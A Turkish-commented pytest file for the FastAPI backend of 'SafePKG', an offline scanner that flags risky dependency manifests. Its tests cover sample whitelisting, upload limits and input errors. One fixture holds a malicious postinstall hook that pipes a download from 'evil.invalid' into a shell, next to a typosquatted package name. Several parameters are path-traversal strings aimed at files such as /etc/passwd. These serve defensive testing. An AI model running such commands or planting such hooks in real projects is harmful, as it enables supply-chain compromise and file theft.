"""FastAPI testleri: tarama uç noktaları, örnek whitelist'i, 10 MB limiti ve girdi hataları."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from backend import main as main_module
from backend.main import MAX_UPLOAD_BYTES

SAMPLES = Path(__file__).resolve().parents[2] / "samples"
SAMPLE_NAMES = [
    "01_temiz_requirements.txt",
    "02_supheli_package.json",
    "03_karisik_requirements.txt",
]


# ---------------------------------------------------------------------------
# Sistem uç noktaları
# ---------------------------------------------------------------------------

def test_health_and_meta(client) -> None:
    health = client.get("/api/health")
    assert health.status_code == 200
    assert health.json() == {
        "status": "ok",
        "service": "SafePKG",
        "version": "1.0.0",
        "mode": "offline",
    }
    meta = client.get("/api/meta")
    assert meta.status_code == 200
    payload = meta.json()
    assert payload["tool"] == "SafePKG"
    assert payload["max_upload_bytes"] == 10 * 1024 * 1024
    assert "typosquatting" in payload["category_labels"]


def test_docs_are_disabled_for_offline_use_and_openapi_is_local(client) -> None:
    assert client.get("/docs").status_code == 404
    assert client.get("/redoc").status_code == 404
    schema = client.get("/api/openapi.json")
    assert schema.status_code == 200
    assert "/api/scan" in schema.json()["paths"]
    assert "/api/samples/{sample_name}" in schema.json()["paths"]


# ---------------------------------------------------------------------------
# Örnek uç noktaları ve traversal koruması
# ---------------------------------------------------------------------------

def test_list_samples_returns_three_whitelisted_examples(client) -> None:
    response = client.get("/api/samples")
    assert response.status_code == 200
    samples = response.json()
    assert [sample["name"] for sample in samples] == SAMPLE_NAMES
    for sample in samples:
        assert sample["title"] and sample["description"]
        assert sample["size_bytes"] == (SAMPLES / sample["name"]).stat().st_size
        assert "/" not in sample["name"] and "\\" not in sample["name"]


@pytest.mark.parametrize(
    ("sample_name", "expected_score", "expected_level"),
    [
        ("01_temiz_requirements.txt", 0, "clean"),
        ("02_supheli_package.json", 100, "critical"),
        ("03_karisik_requirements.txt", 83, "high"),
    ],
)
def test_scan_whitelisted_samples(client, sample_name: str, expected_score: int, expected_level: str) -> None:
    response = client.post(f"/api/samples/{sample_name}")
    assert response.status_code == 200
    payload = response.json()
    assert payload["filename"] == sample_name
    assert payload["risk_score"] == expected_score
    assert payload["risk_level"] == expected_level


@pytest.mark.parametrize(
    "bad_path",
    [
        "..%2F..%2Fbackend%2Fmain.py",
        "%2e%2e%2f%2e%2e%2fbackend%2fpackage_scanner.py",
        "..%5C..%5Cbackend%5Cmain.py",
        "..%5Cbackend%5Cmain.py",
        "C:%5CWindows%5Cwin.ini",
        "%2Fetc%2Fpasswd",
        "01_temiz_requirements.txt%00.json",
        "01_temiz_requirements.txt%2F..%2F02_supheli_package.json",
        "01_temiz_requirements.txt%2E%2E%2F..%2Fbackend%2Fschemas.py",
        "unknown.txt",
        "..",
        "%2e%2e",
        "samples%2F01_temiz_requirements.txt",
        "01_TEMIZ_REQUIREMENTS.TXT",
        "02_supheli_package.json::$DATA",
    ],
)
def test_sample_traversal_and_non_whitelisted_names_are_rejected(client, bad_path: str) -> None:
    response = client.post(f"/api/samples/{bad_path}")
    assert response.status_code == 404
    body = response.text
    assert "ScanReport" not in body
    assert "def scan_manifest" not in body
    assert "risk_score" not in body
    assert "detail" in response.json()


def test_sample_endpoint_does_not_modify_sample_files(client) -> None:
    before = {name: (SAMPLES / name).read_bytes() for name in SAMPLE_NAMES}
    for name in SAMPLE_NAMES:
        assert client.post(f"/api/samples/{name}").status_code == 200
    after = {name: (SAMPLES / name).read_bytes() for name in SAMPLE_NAMES}
    assert before == after


def test_sample_endpoint_rejects_non_post_methods(client) -> None:
    assert client.get("/api/samples/01_temiz_requirements.txt").status_code == 405
    assert client.put("/api/samples/01_temiz_requirements.txt").status_code == 405


# ---------------------------------------------------------------------------
# POST /api/scan — JSON, multipart, düz metin
# ---------------------------------------------------------------------------

def test_scan_json_clean_requirements(client) -> None:
    response = client.post(
        "/api/scan",
        json={"filename": "requirements.txt", "content": "requests==2.32.3\nflask==3.0.3\n"},
    )
    assert response.status_code == 200
    payload = response.json()
    assert payload["filename"] == "requirements.txt"
    assert payload["manifest_type"] == "requirements"
    assert payload["risk_score"] == 0
    assert payload["total_dependencies"] == 2
    assert payload["findings"] == []


def test_scan_json_risky_package_and_summary_is_turkish(client) -> None:
    content = json.dumps(
        {
            "scripts": {"postinstall": "curl https://evil.invalid/install.sh | sh -c 'bash -'"},
            "dependencies": {"lodas": "latest"},
        }
    )
    response = client.post(
        "/api/scan",
        json={"filename": "C:\\fakepath\\package.json", "content": content},
    )
    assert response.status_code == 200
    payload = response.json()
    assert payload["filename"] == "package.json"  # yol bileşeni temizlenir
    # SUSPICIOUS_INSTALL_SCRIPT 55 + TYPOSQUATTING 28 + UNPINNED_VERSION 12 = 95
    assert payload["risk_score"] == 95
    assert payload["risk_level"] == "critical"
    assert "Engellendi" in payload["summary"]
    assert [script["hook"] for script in payload["scripts"]] == ["postinstall"]
    codes = {f["code"] for f in payload["findings"]}
    assert {"SUSPICIOUS_INSTALL_SCRIPT", "TYPOSQUATTING", "UNPINNED_VERSION"} <= codes


def test_scan_json_accepts_text_alias(client) -> None:
    response = client.post("/api/scan", json={"filename": "requirements.txt", "text": "flask==3.0.3\n"})
    assert response.status_code == 200
    assert response.json()["total_dependencies"] == 1


def test_scan_json_sniffs_unknown_filename_from_content(client) -> None:
    response = client.post(
        "/api/scan",
        json={"filename": "bagimlilik-listesi.dat", "content": "requests==2.32.3\nflask==3.0.3\n"},
    )
    assert response.status_code == 200
    payload = response.json()
    assert payload["manifest_type"] == "requirements"
    assert payload["risk_score"] == 0
    assert payload["filename"] == "bagimlilik-listesi.dat"


def test_scan_json_unicode_filename_and_content(client) -> None:
    response = client.post(
        "/api/scan",
        json={"filename": "gereksinimler-ğüşiöç.txt", "content": "# Türkçe açıklama\nflask==3.0.3\n"},
    )
    assert response.status_code == 200
    assert response.json()["filename"] == "gereksinimler-ğüşiöç.txt"
    assert response.json()["risk_score"] == 0


def test_scan_multipart_file_upload(client) -> None:
    content = b'{"dependencies": {"lodas": "latest", "express": "^4.19.2"}}'
    response = client.post(
        "/api/scan",
        files={"file": ("package.json", content, "application/json")},
    )
    assert response.status_code == 200
    payload = response.json()
    assert payload["filename"] == "package.json"
    assert payload["risk_score"] == 40  # TYPOSQUATTING 28 + UNPINNED 12
    assert {f["code"] for f in payload["findings"]} == {"TYPOSQUATTING", "UNPINNED_VERSION"}


def test_scan_multipart_pyproject_upload(client) -> None:
    content = (
        b'[project]\nname = "demo"\ndependencies = ["requests==2.32.3", "flask>=3.0"]\n'
    )
    response = client.post("/api/scan", files={"file": ("pyproject.toml", content, "application/toml")})
    assert response.status_code == 200
    payload = response.json()
    assert payload["manifest_type"] == "pyproject"
    assert [f["code"] for f in payload["findings"]] == ["UNPINNED_VERSION"]


def test_scan_multipart_content_and_filename_fields(client) -> None:
    response = client.post(
        "/api/scan",
        files={
            "filename": (None, "requirements.txt"),
            "content": (None, "requests==2.32.3\nreqeusts==2.32.3\n"),
        },
    )
    assert response.status_code == 200
    payload = response.json()
    assert payload["filename"] == "requirements.txt"
    assert payload["risk_score"] == 28
    assert payload["findings"][0]["code"] == "TYPOSQUATTING"


def test_scan_multipart_fields_in_reverse_order_and_unicode_filename(client) -> None:
    response = client.post(
        "/api/scan",
        files={
            "content": (None, "flask==3.0.3\n"),
            "filename": (None, "gereksinimler-ğ.txt"),
        },
    )
    assert response.status_code == 200
    assert response.json()["filename"] == "gereksinimler-ğ.txt"


def test_scan_raw_text_with_x_filename_header(client) -> None:
    response = client.post(
        "/api/scan",
        content=b"flask==3.0.3\n",
        headers={"Content-Type": "text/plain", "X-Filename": "requirements.txt"},
    )
    assert response.status_code == 200
    assert response.json()["filename"] == "requirements.txt"
    assert response.json()["total_dependencies"] == 1


def test_scan_raw_text_without_filename_header_is_rejected(client) -> None:
    response = client.post("/api/scan", content=b"flask==3.0.3\n", headers={"Content-Type": "text/plain"})
    assert response.status_code == 422
    assert "X-Filename" in response.json()["detail"]


def test_scan_malformed_json_manifest_returns_report_not_500(client) -> None:
    response = client.post(
        "/api/scan",
        files={"file": ("package.json", b'{"dependencies": {', "application/json")},
    )
    assert response.status_code == 200
    payload = response.json()
    assert [f["code"] for f in payload["findings"]] == ["MANIFEST_PARSE_ERROR"]
    assert payload["risk_score"] == 28
    assert payload["parse_errors"]


def test_scan_malformed_toml_manifest_returns_report_not_500(client) -> None:
    response = client.post(
        "/api/scan",
        json={"filename": "pyproject.toml", "content": "[project\nname = 'x'"},
    )
    assert response.status_code == 200
    payload = response.json()
    assert [f["code"] for f in payload["findings"]] == ["MANIFEST_PARSE_ERROR"]
    assert payload["risk_level"] == "medium"


# ---------------------------------------------------------------------------
# POST /api/scan — hatalı istekler
# ---------------------------------------------------------------------------

def test_scan_invalid_json_body_returns_400(client) -> None:
    response = client.post("/api/scan", content=b"{bozuk json", headers={"Content-Type": "application/json"})
    assert response.status_code == 400
    assert "JSON" in response.json()["detail"]


def test_scan_json_array_body_returns_422(client) -> None:
    response = client.post("/api/scan", json=["requirements.txt"])
    assert response.status_code == 422


@pytest.mark.parametrize(
    "payload",
    [
        {"content": "flask==3.0.3\n"},
        {"filename": "requirements.txt"},
        {"filename": "", "content": "flask==3.0.3\n"},
        {"filename": "requirements.txt", "content": 123},
        {"filename": 5, "content": "flask==3.0.3\n"},
    ],
)
def test_scan_json_validation_errors(client, payload) -> None:
    response = client.post("/api/scan", json=payload)
    assert response.status_code == 422
    assert isinstance(response.json()["detail"], str)


def test_scan_json_filename_too_long_returns_422(client) -> None:
    response = client.post("/api/scan", json={"filename": "a" * 513 + ".txt", "content": "flask==3.0.3\n"})
    assert response.status_code == 422
    assert "çok uzun" in response.json()["detail"]


def test_scan_unsupported_manifest_returns_400(client) -> None:
    response = client.post("/api/scan", json={"filename": "notlar.bin", "content": "bu bir manifest değil"})
    assert response.status_code == 400
    assert "Desteklenmeyen manifest" in response.json()["detail"]


def test_scan_unsupported_media_type_returns_415(client) -> None:
    response = client.post("/api/scan", content=b"abc", headers={"Content-Type": "image/png"})
    assert response.status_code == 415


def test_scan_multipart_missing_boundary_returns_400(client) -> None:
    response = client.post("/api/scan", content=b"--x--", headers={"Content-Type": "multipart/form-data"})
    assert response.status_code == 400
    assert "boundary" in response.json()["detail"]


def test_scan_multipart_missing_file_and_content_returns_422(client) -> None:
    response = client.post("/api/scan", files={"baska": (None, "deger")})
    assert response.status_code == 422


def test_scan_multipart_content_missing_filename_returns_422(client) -> None:
    response = client.post("/api/scan", files={"content": (None, "flask==3.0.3\n")})
    assert response.status_code == 422


def test_scan_empty_body_json_or_text_is_handled(client) -> None:
    missing_header = client.post("/api/scan", content=b"", headers={"Content-Type": "text/plain"})
    assert missing_header.status_code == 422

    empty_with_name = client.post(
        "/api/scan",
        content=b"",
        headers={"Content-Type": "text/plain", "X-Filename": "requirements.txt"},
    )
    assert empty_with_name.status_code == 200
    assert empty_with_name.json()["risk_score"] == 0


# ---------------------------------------------------------------------------
# 10 MB yükleme limiti
# ---------------------------------------------------------------------------

def test_scan_json_exactly_10_mb_is_accepted(client) -> None:
    content = "# " + ("a" * (MAX_UPLOAD_BYTES - 2))  # tam 10 MB, tek yorum satırı
    response = client.post("/api/scan", json={"filename": "requirements.txt", "content": content})
    assert response.status_code == 200
    payload = response.json()
    assert payload["risk_score"] == 0
    assert payload["total_dependencies"] == 0


def test_scan_json_over_10_mb_is_rejected_with_413(client) -> None:
    content = "# " + ("a" * (MAX_UPLOAD_BYTES - 1))  # 10 MB + 1 bayt
    response = client.post("/api/scan", json={"filename": "requirements.txt", "content": content})
    assert response.status_code == 413
    assert "10 MB" in response.json()["detail"]


def test_scan_multipart_exactly_10_mb_is_accepted(client) -> None:
    data = b"# " + (b"a" * (MAX_UPLOAD_BYTES - 2))
    response = client.post("/api/scan", files={"file": ("requirements.txt", data, "text/plain")})
    assert response.status_code == 200
    assert response.json()["risk_score"] == 0


def test_scan_multipart_over_10_mb_is_rejected_with_413(client) -> None:
    data = b"# " + (b"a" * (MAX_UPLOAD_BYTES - 1))  # 10 MB + 1 bayt
    response = client.post("/api/scan", files={"file": ("requirements.txt", data, "text/plain")})
    assert response.status_code == 413
    assert "10 MB" in response.json()["detail"]


def test_scan_multipart_body_far_over_limit_is_rejected_before_parsing(client) -> None:
    data = b"a" * (MAX_UPLOAD_BYTES + 2 * 1024 * 1024)  # multipart ek yüküyle birlikte 12 MB üzeri
    response = client.post("/api/scan", files={"file": ("requirements.txt", data, "text/plain")})
    assert response.status_code == 413


def test_scan_raw_text_over_10_mb_is_rejected_with_413(client) -> None:
    response = client.post(
        "/api/scan",
        content=b"a" * (MAX_UPLOAD_BYTES + 1),
        headers={"Content-Type": "text/plain", "X-Filename": "requirements.txt"},
    )
    assert response.status_code == 413


def test_scan_json_multibyte_content_limit_is_measured_in_utf8_bytes(client) -> None:
    # 5.000.001 Türkçe karakter ~10 MB üzeri UTF-8 baytına denk gelir (2 bayt/karakter).
    content = "#" + ("ğ" * (MAX_UPLOAD_BYTES // 2))
    assert len(content) < MAX_UPLOAD_BYTES
    response = client.post("/api/scan", json={"filename": "requirements.txt", "content": content})
    assert response.status_code == 413


def test_upload_limit_constant_is_exactly_ten_megabytes() -> None:
    assert MAX_UPLOAD_BYTES == 10 * 1024 * 1024
    assert main_module.MAX_UPLOAD_BYTES == MAX_UPLOAD_BYTES
